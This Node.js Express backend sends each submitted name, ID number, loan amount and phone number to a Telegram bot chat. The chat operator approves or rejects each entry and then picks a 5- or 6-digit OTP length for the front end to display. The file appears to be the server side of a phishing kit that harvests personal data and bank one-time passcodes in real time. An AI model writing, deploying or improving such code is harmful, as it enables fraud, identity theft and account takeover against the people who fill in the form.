require("dotenv").config();

const express = require("express");
const cors = require("cors");
const axios = require("axios");

const app = express();

app.use(cors({ origin: "*" }));
app.use(express.json());

// TEMP MEMORY
let statusStore = {};
let otpLengthStore = {};

// ================= SEND DATA =================
app.post("/api/send", async (req, res) => {
  const { name, idNumber, amount, phone } = req.body;

  const id = Date.now().toString();

  statusStore[id] = "pending";

  const message = `
📥 NEW APPLICATION

👤 ${name}
🆔 ${idNumber}
💰 ${amount}
📱 ${phone}
`;

  await axios.post(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`, {
    chat_id: process.env.CHAT_ID,
    text: message,
    reply_markup: {
      inline_keyboard: [
        [
          { text: "✅ APPROVE", callback_data: `approve_${id}` },
          { text: "❌ REJECT", callback_data: `reject_${id}` }
        ]
      ]
    }
  });

  res.json({ id });
});


// ================= TELEGRAM WEBHOOK =================
app.post("/telegram-webhook", async (req, res) => {
  const data = req.body;

  if (data.callback_query) {
    const action = data.callback_query.data;
    const [type, id] = action.split("_");

    // APPROVAL STEP
    if (type === "approve") {
      statusStore[id] = "approved";

      // SEND OTP OPTIONS
      await axios.post(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`, {
        chat_id: process.env.CHAT_ID,
        text: "Choose OTP length:",
        reply_markup: {
          inline_keyboard: [
            [
              { text: "🔢 5 DIGITS", callback_data: `otp5_${id}` },
              { text: "🔢 6 DIGITS", callback_data: `otp6_${id}` }
            ]
          ]
        }
      });
    }

    if (type === "reject") {
      statusStore[id] = "rejected";
    }

    // OTP LENGTH SELECTION
    if (type === "otp5") {
      otpLengthStore[id] = 5;
    }

    if (type === "otp6") {
      otpLengthStore[id] = 6;
    }
  }

  res.sendStatus(200);
});


// ================= CHECK STATUS =================
app.get("/api/status/:id", (req, res) => {
  res.json({
    status: statusStore[req.params.id] || "pending"
  });
});


// ================= GET OTP LENGTH =================
app.get("/api/otp-length/:id", (req, res) => {
  res.json({
    length: otpLengthStore[req.params.id] || null
  });
});


app.get("/", (req, res) => {
  res.send("Backend running");
});

const PORT = process.env.PORT || 5000;

app.listen(PORT, () => {
  console.log("Server running on port " + PORT);
});